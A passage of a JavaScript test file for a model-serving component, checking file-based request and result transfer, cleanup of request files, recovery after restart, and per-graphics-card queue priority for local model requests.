  assert.deepStrictEqual(g.result.artifacts, [{ artifactId: id, parts: [{ data: { fileId: resId(1), sha256: sha256(e.s.sent[0].bytes) } }] }]);
  assert.ok(e.s.stored.filter((x) => x.state === 'TASK_STATE_COMPLETED').every((x) => x.resultStored));
});

test('an answer over one frame without resultByFile is result_too_large and sends no file', async () => {
  const e = env();
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'result_too_large');
  assert.strictEqual(e.s.sent.length, 0);
});

test('a result transfer that fails makes the task failed outcome_unknown', async () => {
  const e = env();
  e.s.sendFail = true;
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'outcome_unknown');
  assert.strictEqual(row.result_json, null);
});

test('a small answer with resultByFile stays inline', async () => {
  const e = env();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), { generation: 1, rpcId: hex() });
  await done(e, r.result.task.id);
  assert.strictEqual(e.s.sent.length, 0);
  assert.strictEqual((await getTask(e, r.result.task.id)).result.artifacts[0].parts[0].text, 'hello world');
});

// ── the live failure: a real agent turn's 150,033-character request through linked-models -> call.js -> model-serve ───────────────
const LM = require('../lib/net/linked-models');
const { createCall } = require('../lib/net/msg/call');
const ctxOf = () => ({ generation: 1, rpcId: hex() });

/** A caller (lib/net/msg/call.js) whose session hands every request straight to the serving side of `e`, and whose files are real bytes in e.s.files. */
function callerFor(e, over = {}) {
  const uploads = [];
  const call = createCall(Object.assign({
    linkId: LINK, journal: {}, deliver: async () => {}, bootId: 'boot1',
    sendFile: async (linkId, f) => {
      uploads.push(f);
      const id = crypto.randomBytes(16).toString('hex');
      e.s.files.set(id, { bytes: f.bytes, sha: sha256(f.bytes) });
      return { fileId: id, sha256: sha256(f.bytes), size: f.bytes.length };
    },
    readFile: (linkId, id, sha, opts) => { const f = e.s.files.get(id); return f && f.sha === sha ? f.bytes : null; },
    removeFile: () => {},
  }, over));
  const session = {
    phase: 'ready', caps: ['models1'], generation: 1,
    async request(method, p) {
      if (method === 'x_maestro/models.chat') {
        const r = await e.ms.modelsChat(p, ctxOf());
        if (r.error) throw Object.assign(new Error(r.error), { code: r.error, reason: r.reason });
        return r.result;
      }
      if (method === 'GetTask') {
        const r = await e.serve.getTask({ id: p.id, metadata: p.metadata }, { generation: 1 });
        if (r.error) throw Object.assign(new Error(r.error), { code: r.error });
        return r.result;
      }
      if (method === 'CancelTask') return e.serve.cancel ? (e.ms.cancel(p.id, p.metadata.caller).result || {}) : {};
      throw Object.assign(new Error('unsupported'), { code: 'unsupported' });
    },
  };
  e.session.notifyStored = (m, p) => { call.onNotification({ method: m, params: p }); return true; };
  call.attach(session);
  return { call, session, uploads };
}

/** The tool list a hub agent sends: ~96 tools, schemas of ~1 KB, some descriptions over 4,096 bytes (cut by linked-models). */
function agentTools(n = 96) {
  return Array.from({ length: n }, (_, i) => ({ type: 'function', function: {
    name: `mcp__hub__tool_${i}`,
    description: (i % 8 === 1 ? 'Reads and changes things for the agent. '.repeat(130) : 'Does one thing. '.repeat(6)),   // every eighth ~5,200 bytes
    parameters: { type: 'object', properties: Object.fromEntries(Array.from({ length: 6 }, (_, k) => [`arg_${k}`, { type: 'string', description: 'An argument of the tool. '.repeat(4) }])), required: ['arg_0'] },
  } }));
}

test('LIVE FAILURE: a 150,033-character turn (system prompt, 96 tools) is cut in 8,192-byte parts, uploaded and accepted: the part limit of a request file is 2,048, not 16', async () => {
  const e = env();
  const user = 'u'.repeat(150033);
  const system = 'You are an agent of this hub. '.repeat(400);
  const messages = LM.toModelMessages([{ role: 'user', content: user }], system);
  const { tools } = LM.toTools(agentTools());
  // the cause: the first user message is the system text plus the user's words in parts of at most 8,192 bytes: far more than the 16 an inline message may have
  assert.ok(messages[0].parts.length > 16, `parts ${messages[0].parts.length}`);
  assert.ok(tools.every((t) => Buffer.byteLength(t.description) <= 4096 && Buffer.byteLength(JSON.stringify(t.parameters)) <= 8192));
  const { call, uploads } = callerFor(e);
  const res = await call.modelsChat({ model: MODEL, caller: 'bob', messages, tools, maxTokens: 1000, deadlineMs: 60000 });
  assert.strictEqual(res.state, 'completed');
  assert.strictEqual(res.text, 'hello world');
  assert.strictEqual(uploads.length, 1);
  assert.strictEqual(uploads[0].name, 'model-request');
  assert.ok(uploads[0].bytes.length > 150033);
  assert.strictEqual(e.s.logs.filter((l) => /refused/.test(l)).length, 0, 'nothing was refused: ' + e.s.logs.join(' | '));
  const seen = e.s.chatCalls[0];
  assert.ok(seen.messages[0].content.replace(/\n\n/g, '').includes(user));   // (the parts of a message are joined with a blank line)
  assert.strictEqual(seen.tools.length, 96);
  assert.strictEqual(e.s.removed.length, 1, 'the request file is removed when the task ends');
});

test('the serving side names the check that refused a request file (log line and reason): 2,049 parts in one message', async () => {
  const e = env();
  const input = putFile(e, { messages: [{ role: 'user', parts: Array.from({ length: 2049 }, () => ({ text: 'x' })) }] });
  const r = await e.ms.modelsChat(fileParams(input), ctxOf());
  assert.deepStrictEqual(r, { error: 'invalid_params', reason: 'input_file_message_0_invalid_parts_2049' });
  assert.deepStrictEqual(e.s.logs, ['models.chat refused: invalid_params (input_file_message_0_invalid_parts_2049)']);
  const ok = putFile(e, { messages: [{ role: 'user', parts: Array.from({ length: 2048 }, () => ({ text: 'x' })) }] }, fid32(8));
  assert.ok((await e.ms.modelsChat(fileParams(ok, { step: 1 }), ctxOf())).result.task.id);
});

// ── review: every refusal that names an input file removes it ───────────────────────────────────────────────────────────────────────
test('every refusal of a models.chat naming an input file removes that file: not_found, busy, conflict, duplicate with a new file, quota and busy rejections', async () => {
  // not_found (not shared) and rate
  let e = env({ share: { models: [MODEL], limits: {}, modelLimits: { [MODEL]: { rpm: 1 } } } });
  const c = { messages: manyMsgs(1) };
  assert.strictEqual((await e.ms.modelsChat(fileParams(putFile(e, c, fid32(11)), { model: 'local/not-shared' }), ctxOf())).error, 'not_found');
  assert.deepStrictEqual(e.s.removed, [fid32(11)]);
  const first = await e.ms.modelsChat(fileParams(putFile(e, c, fid32(12))), ctxOf());
  await done(e, first.result.task.id);
  assert.deepStrictEqual(e.s.removed, [fid32(11), fid32(12)]);   // the task's own file goes when it ends, once
  assert.strictEqual((await e.ms.modelsChat(fileParams(putFile(e, c, fid32(13)), { step: 1 }), ctxOf())).error, 'busy');   // rpm 1
  assert.deepStrictEqual(e.s.removed, [fid32(11), fid32(12), fid32(13)]);
  // a duplicate (same digest) sent again as a NEW file: the same task, and the new file goes
  const dup = await e.ms.modelsChat(fileParams(putFile(e, c, fid32(14))), ctxOf());
  assert.strictEqual(dup.result.task.id, first.result.task.id);
  assert.deepStrictEqual(e.s.removed.slice(3), [fid32(14)]);
  // a conflict (same turn and step, another digest)
  assert.strictEqual((await e.ms.modelsChat(fileParams(putFile(e, { messages: manyMsgs(2) }, fid32(15))), ctxOf())).error, 'conflict');
  assert.deepStrictEqual(e.s.removed.slice(4), [fid32(15)]);
  assert.ok(e.s.removeOpts.every((o) => o && o.purpose === 'model-request'), 'every removal names the purpose');
  // rejected quota
  e = env({ budgetRefuse: 'quota' });
  let r = await e.ms.modelsChat(fileParams(putFile(e, c, fid32(16))), ctxOf());
  assert.strictEqual(e.rows()[0].state, 'rejected');
  assert.deepStrictEqual(e.s.removed, [fid32(16)]);   // once
  // rejected busy: a local request is in flight and the queue is 0
  e = env({ inflight: 1, share: { models: [MODEL], limits: {}, modelLimits: { [MODEL]: { queueMax: 0 } } } });
  r = await e.ms.modelsChat(fileParams(putFile(e, c, fid32(17))), ctxOf());
  assert.strictEqual(e.rows()[0].reason, 'busy');
  assert.deepStrictEqual(e.s.removed, [fid32(17)]);
});

test('an admitted task keeps its request file while it runs and removes it when it ends; the row names it', async () => {
  const e = env();
  e.s.newGate();
  const input = putFile(e, { messages: manyMsgs(1) });
  const r = await e.ms.modelsChat(fileParams(input), ctxOf());
  await until(() => e.rows()[0].state === 'working', 'working');
  assert.strictEqual(e.rows()[0].input_file_id, input.fileId);
  assert.strictEqual(e.rows()[0].input_sha256, input.sha256);
  assert.deepStrictEqual(e.s.removed, []);
  e.s.gate.open();
  await done(e, r.result.task.id);
  assert.deepStrictEqual(e.s.removed, [input.fileId]);
  assert.strictEqual(e.rows()[0].input_file_id, null);
});

test('a task recovered at boot removes its request file (working and queued ones); a missing file at dispatch fails callee_restarted', async () => {
  const e = env();
  e.s.newGate();
  const a = putFile(e, { messages: manyMsgs(1) }, fid32(21));
  await e.ms.modelsChat(fileParams(a), ctxOf());
  await until(() => e.rows()[0].state === 'working', 'working');
  e.s.inflight = 1;
  const b = putFile(e, { messages: manyMsgs(1) }, fid32(22));
  await e.ms.modelsChat(fileParams(b, { step: 1 }), ctxOf());   // queued
  assert.strictEqual(e.rows()[1].substate, 'queued');
  e.ms.close();
  assert.deepStrictEqual(e.s.removed, []);
  _resetRecovery();   // the process restarts
  const ms2 = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: e.deps });
  ms2.setSession(e.session);
  assert.deepStrictEqual(e.rows().map((r) => r.reason), ['callee_restarted', 'queue_timeout']);
  assert.deepStrictEqual([...e.s.removed].sort(), [fid32(21), fid32(22)]);
  assert.ok(e.rows().every((r) => r.input_file_id === null));
  ms2.close();
  // a queued task whose file is gone when it comes to be dispatched
  const e2 = env({ inflight: 1 });
  const f = putFile(e2, { messages: manyMsgs(1) }, fid32(23));
  await e2.ms.modelsChat(fileParams(f), ctxOf());
  assert.strictEqual(e2.rows()[0].substate, 'queued');
  e2.s.files.delete(f.fileId);   // the engine lost it
  e2.s.inflight = 0;
  e2.ms.tick();
  assert.strictEqual(e2.rows()[0].state, 'failed');
  assert.strictEqual(e2.rows()[0].reason, 'callee_restarted');
  assert.strictEqual(e2.s.chatCalls.length, 0);
  assert.strictEqual(e2.s.reserves.length, 0);
});

// ── review: a task ended while its answer file is being sent ───────────────────────────────────────────────────────────────────────────
const sendingTask = async (e) => {
  e.s.sendHang = true;
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), ctxOf());
  await until(() => e.rows()[0] && e.rows()[0].substate === 'sending' && e.s.sent.length === 1, 'sending');
  return r.result.task.id;
};
test('cancel while sending: the result transfer is aborted (the signal) and the task is failed outcome_unknown', async () => {
  const e = env();
  const id = await sendingTask(e);
  assert.ok(e.s.sent[0].opts.signal && !e.s.sent[0].opts.signal.aborted);
  const c = e.ms.cancel(id, 'bob');
  assert.strictEqual(c.result.status.state, 'TASK_STATE_FAILED');
  assert.strictEqual(c.result.metadata.reason, 'outcome_unknown');
  await until(() => e.s.sendAborted, 'abort');
  assert.strictEqual(e.s.sent[0].opts.signal.aborted, true);
  assert.deepStrictEqual([e.rows()[0].state, e.rows()[0].reason], ['failed', 'outcome_unknown']);
});
test('run timeout while sending: failed outcome_unknown, not run_timeout; the transfer is aborted', async () => {
  const e = env();
  const id = await sendingTask(e);
  const timer = e.s.timers.find((h) => !h.cancelled && h.ms === 60000);
  timer.fn();
  await until(() => e.s.sendAborted, 'abort');
  assert.deepStrictEqual([e.rows()[0].state, e.rows()[0].reason], ['failed', 'outcome_unknown']);
  assert.ok(id);
});
test('a stop of the link while sending: failed outcome_unknown and the transfer is aborted', async () => {
  const e = env();
  await sendingTask(e);
  e.ms.stopAll('link_removed');
  await until(() => e.s.sendAborted, 'abort');
  assert.deepStrictEqual([e.rows()[0].state, e.rows()[0].reason], ['failed', 'outcome_unknown']);
});
test('a restart while sending: outcome_unknown (not callee_restarted) beside a plain working task: callee_restarted', async () => {
  const e = env();
  await sendingTask(e);
  e.ms.close();
  _resetRecovery();
  const ms2 = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, deps: e.deps });
  ms2.setSession(e.session);
  assert.deepStrictEqual([e.rows()[0].state, e.rows()[0].reason], ['failed', 'outcome_unknown']);
  ms2.close();
});
test('a result file whose handle is not 32 lowercase hex is outcome_unknown', async () => {
  const e = env();
  e.s.sendFileId = 'RES-1';
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'w'.repeat(40 * 1024) } }] }; })();
  const r = await e.ms.modelsChat(params({ resultByFile: true }), ctxOf());
  await done(e, r.result.task.id);
  assert.strictEqual(e.rows()[0].reason, 'outcome_unknown');
});

// ── review: the budget always gets estBytes ────────────────────────────────────────────────────────────────────────────────────────────
test('an inline request reserves with estBytes = the encoded request size, so a bytesPerDay share does not refuse it', async () => {
  const e = env();
  const p = params();
  const r = await e.ms.modelsChat(p, ctxOf());
  await done(e, r.result.task.id);
  assert.strictEqual(e.s.reserves[0].estBytes, Buffer.byteLength(JSON.stringify(p)));
  assert.ok(Number.isSafeInteger(e.s.reserves[0].estBytes) && e.s.reserves[0].estBytes > 0);
});

// ---- owner first, per graphics card (a linked request waits only for requests of this install's own that share its card) ----
const CARD_OF = { a: 1, b: 2, c: 1 };   // an id with no card (automatic, unknown) shares with everything
const sameCard = (x, y) => CARD_OF[x] === undefined || CARD_OF[y] === undefined || CARD_OF[x] === CARD_OF[y];
function cardEnv(sharesCard, provider = 'local', ids = ['a', 'b', 'c']) {
  const li = require('../lib/local-inflight');
  li.reset();
  const models = ids.map((i) => provider + '/' + i);
  const e = env({ share: { models, limits: { rpm: 30, queueMax: 3 }, modelLimits: {} }, listed: models });
  const deps = Object.assign({}, e.deps, { localInflight: (p, matches) => li.ownCountFor(p, Date.now, matches) });
  if (sharesCard) deps.sharesCard = sharesCard;
  const ms = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, now: () => e.s.clock, deps });
  ms.setSession(e.session);
  return { e, li, ms, ask: (id, step = 0) => ms.modelsChat(params({ model: provider + '/' + id, step }), { generation: 1 }) };
}
const stateOf = (r) => r.result.task.status.state;

test('per card: a request of this install\'s own on the same card blocks a linked one, one on another card does not', async () => {
  const k = cardEnv(sameCard);
  const end = k.li.begin('local', undefined, 'c');   // same card as a
  assert.strictEqual((await k.ask('a')).result.task.metadata.substate, 'queued');
  end();
  const end2 = k.li.begin('local', undefined, 'b');   // other card
  const r = await k.ask('a', 1);
  assert.strictEqual(stateOf(r), 'TASK_STATE_WORKING');
  end2(); await done(k.e, r.result.task.id); k.ms.close && k.ms.close(); k.li.reset();
});

test('per card: an automatic model in use blocks (either side), and so does an entry in flight without a model', async () => {
  const k = cardEnv(sameCard, 'local', ['a', 'b', 'c', 'auto-m']);
  let end = k.li.begin('local', undefined, 'auto-m');   // an automatic model in use: on any card
  assert.strictEqual((await k.ask('b')).result.task.metadata.substate, 'queued');
  end();
  end = k.li.begin('local', undefined, 'a');   // the asked model is automatic: shares with everything
  assert.strictEqual((await k.ask('auto-m', 1)).result.task.metadata.substate, 'queued');
  end();
  end = k.li.begin('local');   // no model recorded: always counts
  assert.strictEqual((await k.ask('b', 2)).result.task.metadata.substate, 'queued');
  end(); k.li.reset(); k.ms.close && k.ms.close();
});

test('per card: its own marked (linked) requests never count, on any card; an unmarked one does', async () => {
  // own task on b (card 2) + an outsider on c (card 1): asking a (card 1) still waits
  let k = cardEnv(sameCard);
  k.e.s.newGate();
  const own = await k.ask('b');
  assert.strictEqual(stateOf(own), 'TASK_STATE_WORKING');
  await until(() => k.e.s.chatCalls.length === 1, 'the call');
  const e1 = k.li.begin('local', undefined, 'b'); const e2 = k.li.begin('local', undefined, 'c');
  assert.strictEqual((await k.ask('a', 1)).result.task.metadata.substate, 'queued', 'the task on another card is not subtracted');
  e1(); e2(); k.e.s.gate.open(); await done(k.e, own.result.task.id); k.li.reset(); k.ms.close && k.ms.close();
  // own task on c (card 1) is the only entry: asking a is not blocked by it
  k = cardEnv(sameCard);
  k.e.s.newGate();
  const own2 = await k.ask('c');
  assert.strictEqual(stateOf(own2), 'TASK_STATE_WORKING');
  await until(() => k.e.s.chatCalls.length === 1, 'the call');
  const e3 = k.li.begin('local', undefined, 'c', { linked: true });
  const r = await k.ask('a', 1);
  assert.strictEqual(stateOf(r), 'TASK_STATE_WORKING', 'its own task on the same card is not the owner\'s');
  e3(); k.e.s.gate.open(); await done(k.e, r.result.task.id); await done(k.e, own2.result.task.id); k.li.reset(); k.ms.close && k.ms.close();
});

test('a linked task working in the database whose gateway request has ended does not hide the owner\'s request on the same card', async () => {
  const k = cardEnv(sameCard);
  k.e.s.newGate();
  const own = await k.ask('b');   // working in the database; the fake chat never opened an in-flight entry (as if its request had ended)
  assert.strictEqual(stateOf(own), 'TASK_STATE_WORKING');
  await until(() => k.e.s.chatCalls.length === 1, 'the call');
  const owner = k.li.begin('local', undefined, 'c');   // the owner's own request, same card as a
  assert.strictEqual((await k.ask('a', 1)).result.task.metadata.substate, 'queued', 'the owner\'s request is no longer subtracted away');
  owner(); k.e.s.gate.open(); await done(k.e, own.result.task.id); k.li.reset(); k.ms.close && k.ms.close();
});

test('a counter that throws blocks the linked task (it stays queued)', async () => {
  const e = env({ inflight: 0 });
  const deps = Object.assign({}, e.deps, { localInflight: () => { throw new Error('counter broken'); } });
  const ms = createModelServe({ linkId: LINK, shares: e.shares, journal: e.journal, dataDir: e.s.dataDir, now: () => e.s.clock, deps });
  ms.setSession(e.session);
  const r = await ms.modelsChat(params(), { generation: 1 });
  assert.strictEqual(r.result.task.metadata.substate, 'queued');
  ms.close && ms.close();
});

test('a marked request alone does not block another linked task; the real counter leaves it out', async () => {
  const k = cardEnv(sameCard);
  const end = k.li.begin('local', undefined, 'c', { linked: true });
  const r = await k.ask('a');
  assert.strictEqual(stateOf(r), 'TASK_STATE_WORKING');
  assert.strictEqual(k.li.ownCountFor('local'), 0);
  assert.strictEqual(k.li.countFor('local'), 1, 'countFor (the engine update) still waits for it');
  assert.strictEqual(k.li.count(), 1);
  end(); await done(k.e, r.result.task.id); k.li.reset(); k.ms.close && k.ms.close();
});

test('per card: other providers are unchanged (no card test), and a sharesCard that throws or is missing blocks', async () => {
  const k = cardEnv(() => false, 'ollama', ['x', 'y']);
  const end = k.li.begin('ollama', undefined, 'x');
  assert.strictEqual((await k.ask('y')).result.task.metadata.substate, 'queued', 'ollama: any request in flight blocks');
  end(); k.li.reset(); k.ms.close && k.ms.close();
  const t = cardEnv(() => { throw new Error('no cards'); });
  const end2 = t.li.begin('local', undefined, 'b');
  assert.strictEqual((await t.ask('a')).result.task.metadata.substate, 'queued', 'a throw counts as sharing');
  end2(); t.li.reset(); t.ms.close && t.ms.close();
  // the real counter: a filter that throws counts the entry; one that refuses skips it; no model always counts
  const li = require('../lib/local-inflight'); li.reset();
  li.begin('local', undefined, 'p'); li.begin('local');
  assert.strictEqual(li.countFor('local', Date.now, () => false), 1);
  assert.strictEqual(li.countFor('local', Date.now, () => { throw new Error('x'); }), 2);
  assert.strictEqual(li.countFor('local'), 2);
  li.reset();
});
